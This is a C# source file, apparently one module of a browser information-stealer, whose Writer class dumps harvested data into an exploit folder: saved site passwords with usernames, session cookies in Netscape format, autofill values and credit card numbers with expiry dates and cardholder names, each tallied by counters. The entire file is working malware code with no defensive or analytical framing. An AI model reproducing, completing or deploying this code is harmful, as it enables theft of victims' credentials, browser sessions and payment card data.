using System.IO;
using System.Threading.Tasks;

namespace SHARP
{
    class Writer
    {
        static string CookiesPath = Path.Combine(Help.ExploitDir, "Cookies");
        static string ExDir = Help.ExploitDir;
        static string AutoFillPath = Path.Combine(Help.ExploitDir, "AutoFill");
        static string CCDir = Path.Combine(Help.ExploitDir, "CC");

        public static async Task WritePasswords(PasswordFormat[] passwords)
        {
            string passwordsFilePath = Path.Combine(ExDir, "Passwords.txt");
            using (StreamWriter passwordWriter = new StreamWriter(passwordsFilePath, append: true))
            {
                foreach (var password in passwords)
                {
                    Counting.Passwords++;
                    await passwordWriter.WriteLineAsync($"URL: {password.Url}\nUsername: {password.Username}\nPassword: {password.Password}\r\n");
                }
            }
        }

        public static async Task WriteCookies(CookieFormat[] cookies, string key)
        {
            if (!Directory.Exists(CookiesPath))
            {
                Directory.CreateDirectory(CookiesPath);
            }
            string cookiesFilePath = Path.Combine(CookiesPath, $"Cookies_{key}.txt");
            using (StreamWriter cookieWriter = new StreamWriter(cookiesFilePath))
            {
                foreach (var cookie in cookies)
                {
                    Counting.Cookies++;
                    await cookieWriter.WriteLineAsync($"{cookie.Host}\tTRUE\t{cookie.Path}\tFALSE\t{cookie.Expiry}\t{cookie.Name}\t{cookie.Cookie}\r\n");
                }
            }
        }


        public static async Task WriteAutoFill(AutoFilesFormat[] autofilles, string key)
        {
            if (!Directory.Exists(AutoFillPath))
            {
                Directory.CreateDirectory(AutoFillPath);
            }
            string autofilesPath = Path.Combine(AutoFillPath, $"AutoFill_{key}.txt");
            using (StreamWriter cookieWriter = new StreamWriter(autofilesPath))
            {
                foreach (var autofile in autofilles)
                {
                    Counting.AutoFill++;
                    await cookieWriter.WriteLineAsync($"Name: {autofile.Key}\nValue: {autofile.Value}\r\n");
                }
            }
        }


        public static async Task WriteCreditCards(CreditCardFormat[] creditcards, string key)
        {
            if (!Directory.Exists(CCDir))
            {
                Directory.CreateDirectory(CCDir);
            }
            string creditcardsPath = Path.Combine(CCDir, $"CreditCards_{key}.txt");
            using (StreamWriter cardWriter = new StreamWriter(creditcardsPath))
            {
                foreach (var creditcard in creditcards)
                {
                    Counting.cc++;
                    await cardWriter.WriteLineAsync($"Number: {creditcard.Number}\nExpYear: {creditcard.ExpYear}\nExpMonth: {creditcard.ExpMonth}\nName: {creditcard.Name}\r\n");
                }
            }
        }
    }
}
